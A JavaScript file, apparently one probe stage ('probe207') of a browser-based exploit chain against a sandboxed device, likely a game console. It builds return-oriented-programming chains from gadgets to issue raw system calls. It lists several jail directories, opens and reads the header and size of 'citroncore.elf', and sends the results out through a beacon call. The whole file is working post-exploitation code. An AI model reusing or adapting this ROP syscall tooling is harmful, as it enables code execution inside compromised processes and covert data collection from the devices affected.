// probe207 — inventory the jail's non-app dirs and check citroncore.elf.
//
//   round 0: randomized_path(0, pbuf, &len)
//   round 1: list /system_tmp
//   round 2: list /user
//   round 3: list /av_contents
//   round 4: <app>/common_ex/lib/citroncore.elf  open/read(0x10)/lseek/close
const p207_SYS_OPEN = 5;
const p207_SYS_CLOSE = 6;
const p207_SYS_READ = 3;
const p207_SYS_GETDENTS = 0x110;
const p207_SYS_LSEEK = 0x1de;
const p207_SYS_RANDOMIZED_PATH = 0x25a;
const p207_O_RDONLY = 0;
const p207_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;

let p207_pbuf = 0;
let p207_abuf = 0;
let p207_lenptr = 0;
let p207_fd = 0;
let p207_hdr = 0;
let p207_size = 0;
let p207_dbuf = [];
let p207_count = [];

const p207_DIRS = ['/system_tmp', '/user', '/av_contents'];

function p207_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p207_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p207_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p207_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p207_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p207_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p207_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p207_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p207_pbuf = malloc(0x100);
  p207_abuf = malloc(0x100);
  p207_lenptr = malloc(8);
  p207_fd = malloc(8);
  p207_hdr = malloc(0x40);
  p207_size = malloc(8);
  for (let i = 0; i < 0x100; i++) {
    write8(p207_pbuf + i, 0);
    write8(p207_abuf + i, 0);
  }
  write64(p207_lenptr, 0x100);
  write64(p207_fd, 0);
  for (let i = 0; i < 0x40; i++) write8(p207_hdr + i, 0);
  write64(p207_size, 0);
  for (let i = 0; i < p207_DIRS.length; i++) {
    p207_dbuf.push(malloc(0x2000));
    p207_count.push(malloc(8));
    for (let j = 0; j < 0x2000; j++) write8(p207_dbuf[i] + j, 0);
    write64(p207_count[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p207_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p207_pbuf, p207_lenptr], tag: 'randomized_path' },
    ];
  }

  if (round >= 1 && round <= 3) {
    const idx = round - 1;
    const plan = [p207_write_string_raw(T, p207_abuf, p207_DIRS[idx])];
    const open_raw = p207_call(T, p207_SYS_OPEN, [p207_abuf, p207_O_RDONLY | p207_O_DIRECTORY]);
    open_raw.push(T.pop_rdi, p207_fd, T.store_rax);
    plan.push({ raw: open_raw, tag: 'open_dir' });
    plan.push({ raw: p207_fd_call(T, p207_SYS_GETDENTS, [T.pop_rsi, p207_dbuf[idx], T.pop_rdx, 0x2000]), tag: 'getdents' });
    plan.push({ raw: [T.pop_rdi, p207_count[idx], T.store_rax], tag: 'save_count' });
    plan.push({ raw: p207_fd_call(T, p207_SYS_CLOSE, []), tag: 'close_dir' });
    return plan;
  }

  const len = p207_u32(p207_lenptr);
  const nul = len > 0 ? len - 1 : 10;
  const plan = [p207_write_string_raw(T, p207_pbuf + nul, '/common_ex/lib/citroncore.elf')];
  const open_raw = p207_call(T, p207_SYS_OPEN, [p207_pbuf, p207_O_RDONLY]);
  open_raw.push(T.pop_rdi, p207_fd, T.store_rax);
  plan.push({ raw: open_raw, tag: 'open_citron' });
  plan.push({ raw: p207_fd_call(T, p207_SYS_READ, [T.pop_rsi, p207_hdr, T.pop_rdx, 0x10]), tag: 'read_citron' });
  plan.push({ raw: p207_fd_call(T, p207_SYS_LSEEK, [T.pop_rsi, 0, T.pop_rdx, 2]), tag: 'lseek_citron' });
  plan.push({ raw: [T.pop_rdi, p207_size, T.store_rax], tag: 'save_size' });
  plan.push({ raw: p207_fd_call(T, p207_SYS_CLOSE, []), tag: 'close_citron' });
  return plan;
}

function p207_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 80) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function p207_magic() {
  let s = '';
  for (let i = 0; i < 8; i++) s += ('00' + stage_view.getUint8(p207_hdr - native_context.stage.backing + i).toString(16)).slice(-2);
  return s;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 5;
}

function poc_finish() {
  let text = `len=${p207_u32(p207_lenptr)}`;
  for (let i = 0; i < p207_DIRS.length; i++) {
    text += `|d${i}=${p207_DIRS[i]}:${p207_u32(p207_count[i])}:${p207_parse(p207_dbuf[i], p207_u32(p207_count[i]))}`;
  }
  text += `|citron=m=${p207_magic()},size=0x${p207_u64(p207_size).toString(16)}`;
  beacon('P207', text);
}
